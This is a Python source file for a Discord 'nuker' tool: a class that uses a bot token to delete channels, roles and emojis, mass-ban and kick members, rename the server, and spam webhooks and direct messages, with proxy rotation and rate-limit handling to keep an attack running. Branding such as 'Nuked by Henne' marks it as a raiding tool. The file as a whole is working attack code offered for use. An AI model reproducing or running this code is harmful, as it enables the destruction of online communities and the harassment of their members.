import requests as req, random, time, base64, threading, os

from Plugins.tools import Tools

from Plugins.colors import my_palette

class Nuking:

    def __init__(self, token: str, guild_id: str) -> None:

        self.headers = {"Authorization": "Bot %s" % token,

                        "X-Audit-Log-Reason": "Trash Nuker"}

        self.guild, self.token = guild_id, token

        self._lock = threading.Lock()

        self._rate_limit_until = 0

    def _request(self, method, url, **kwargs):

        while True:

            wait_time = self._rate_limit_until - time.time()

            if wait_time > 0:

                time.sleep(wait_time)

            try:

                if 'proxies' not in kwargs:

                    kwargs['proxies'] = Tools.proxy()

                if 'headers' not in kwargs:

                    kwargs['headers'] = self.headers

                r = req.request(method, url, **kwargs)

                if r.status_code == 429:

                    with self._lock:

                        if time.time() < self._rate_limit_until:

                            continue

                        try:

                            data = r.json()

                            retry_after = data.get("retry_after", 5)

                        except:

                            retry_after = 5

                        if retry_after <= 5.0:

                            print(f"{my_palette.red}!! RATE LIMIT REACHED !! Auto-waiting {retry_after}s...{my_palette.fuck}")

                            time.sleep(retry_after)

                            self._rate_limit_until = time.time() + retry_after

                            continue

                        print(f"\n{my_palette.red}!! RATE LIMIT REACHED !! Waiting {retry_after}s...{my_palette.fuck}")

                        choice = input(f"{my_palette.better_purpule}[C] Continue (wait) | [Enter] Exit: {my_palette.fuck}").lower().strip()

                        if choice == "c":

                            self._rate_limit_until = time.time() + retry_after

                            continue

                        else:

                            print(f"{my_palette.error}Stopping Bot(s)...{my_palette.fuck}")

                            os._exit(0)

                return r

            except Exception as e:

                print(f"{my_palette.error}Request Error: {e}{my_palette.fuck}")

                return None

    def delete_channel(self, channel_id: str):

        url = Tools.api("/channels/%s" % channel_id)

        r = self._request("DELETE", url)

        return r is not None and r.status_code == 200

    def create_channel(self, name: str, channel_type: int):

        url = Tools.api("/guilds/%s/channels" % self.guild)

        payload = {"name": name, "type": channel_type}

        r = self._request("POST", url, json=payload)

        return r.json()["id"] if r is not None and r.status_code == 201 else False

    def rename_channel(self, name: str, channel: str):

        url = Tools.api(f"/channels/{channel}")

        payload = {"name": name }

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

    def create_role(self, name: str):

        url = Tools.api("/guilds/%s/roles" % self.guild)

        payload = {"name": name, "hoist": True, "mentionable": True, "color": random.randint(0, 16777215)}

        r = self._request("POST", url, json=payload)

        return r.json()["id"] if r is not None and r.status_code == 200 else False

    def delete_role(self, role_id: str):

        url = Tools.api("/guilds/%s/roles/%s" % (self.guild, role_id))

        r = self._request("DELETE", url)

        return r is not None and r.status_code == 204

    def rename_role(self, role_id: str, name: str):

        url = Tools.api("/guilds/%s/roles/%s" % (self.guild, role_id))

        payload = {"name": name, "color": random.randint(0, 16777215)}

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

    def ban(self, member_id: str):

        url = Tools.api(f"guilds/{self.guild}/bans/{member_id}")

        r = self._request("PUT", url)

        return r is not None and r.status_code in [200, 201, 204]

    def unban(self, member_id: str):

        url = Tools.api(f"guilds/{self.guild}/bans/{member_id}")

        r = self._request("DELETE", url)

        return r is not None and r.status_code in [200, 201, 204]

    def kick(self, member_id: str):

        url = Tools.api(f"guilds/{self.guild}/members/{member_id}")

        r = self._request("DELETE", url)

        return r is not None and r.status_code in [200, 201, 204]

    def create_webhook(self, channel: str):

        url = Tools.api(f"/channels/{channel}/webhooks")

        payload = {"name": "Nuked by Henne"}

        r = self._request("POST", url, json=payload)

        return r.json()["url"] if r is not None and r.status_code == 200 and "url" in r.json() else False

    def send_webhook(self, url: str,message: str, times: int):

        payload = {

            "username": "Henne > You",

            "content": message,

            "avatar_url": "https://raw.githubusercontent.com/imhenne187/SilenceOnTop/refs/heads/main/discord/assets/tysmmaisey.png"

        }

        for i in range(times):

            self._request("POST", url, json=payload)

    def send_message(self, channel: str,message: str):

        url = Tools.api(f"channels/{channel}/messages")

        payload = {"content": message}

        r = self._request("POST", url, json=payload)

        return r is not None and r.status_code == 200

    def change_nick(self, member_id: str, nick: str):

        url = Tools.api(f"/guilds/{self.guild}/members/{member_id}")

        payload = {"nick": nick}

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

    def rename_guild(self, name: str):

        url = Tools.api(f"/guilds/{self.guild}")

        payload = {"name": name}

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

    def change_guild_icon(self, icon_path: str):

        url = Tools.api(f"guilds/{self.guild}")

        icon_format = icon_path.split(".")

        icon_format = icon_format[len(icon_format)-1]

        with open(icon_path, "rb") as icon:

            payload = {"icon": f"data:image/{icon_format};base64,{base64.b64encode(icon.read()).decode(encoding='utf8')}"}

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

    def remove_emoji(self, emoji_id: str):

        url = Tools.api(f"guilds/{self.guild}/emojis/{emoji_id}")

        r = self._request("DELETE", url)

        return r is not None and r.status_code in [200, 201, 204]

    def send_direct_message(self, user: str, message: str):

        url = Tools.api("/users/@me/channels")

        payload = {"recipient_id": user}

        r = self._request("POST", url, json=payload)

        if r is None or r.status_code != 200: return False

        return self.send_message(r.json()["id"], message)

    def sussy_create_channel(self):

        url = Tools.api(f"/guilds/{self.guild}")

        payload = {

            "public_updates_channel_id": "1",

            "rules_channel_id": "1"

        }

        r = self._request("PATCH", url, json=payload)

        return r is not None and r.status_code in [200, 201, 204]

